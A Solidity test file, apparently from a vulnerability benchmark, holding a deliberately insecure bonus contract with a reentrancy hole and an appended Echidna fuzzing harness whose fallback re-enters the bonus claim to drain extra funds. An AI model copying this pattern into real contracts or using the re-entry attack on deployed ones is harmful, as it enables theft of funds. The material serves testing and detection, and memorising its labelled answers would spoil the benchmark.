/*
 * @source: https://consensys.github.io/smart-contract-best-practices/known_attacks/
 * @author: consensys
 * @vulnerable_at_lines: 28
 */

pragma solidity ^0.4.0;

contract Reentrancy_bonus{

    // INSECURE
    mapping (address => uint) private userBalances;
    mapping (address => bool) private claimedBonus;
    mapping (address => uint) private rewardsForA;

    function withdrawReward(address recipient) public {
        uint amountToWithdraw = rewardsForA[recipient];
        rewardsForA[recipient] = 0;
        (bool success, ) = recipient.call.value(amountToWithdraw)("");
        require(success);
    }

    function getFirstWithdrawalBonus(address recipient) public {
        require(!claimedBonus[recipient]); // Each recipient should only be able to claim the bonus once

        rewardsForA[recipient] += 100;
        // <yes> <report> REENTRANCY
        withdrawReward(recipient); // At this point, the caller will be able to execute getFirstWithdrawalBonus again.
        claimedBonus[recipient] = true;
    }
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
contract EchidnaHarness {
    Reentrancy_bonus public target;
    uint256 public withdrawn;

    constructor() public payable {
        target = new Reentrancy_bonus();
        // Force-fund the target contract to ensure it has enough balance for the bonus
        address(target).call.value(1 ether)();
    }

    function attack() public {
        target.getFirstWithdrawalBonus(address(this));
        assert(withdrawn <= 100); // An honest actor should not withdraw more than the bonus
    }

    function() public payable {
        withdrawn += msg.value;
        if (withdrawn < 200) {
            target.getFirstWithdrawalBonus(address(this)); // Re-enter to claim bonus again
        }
    }
}
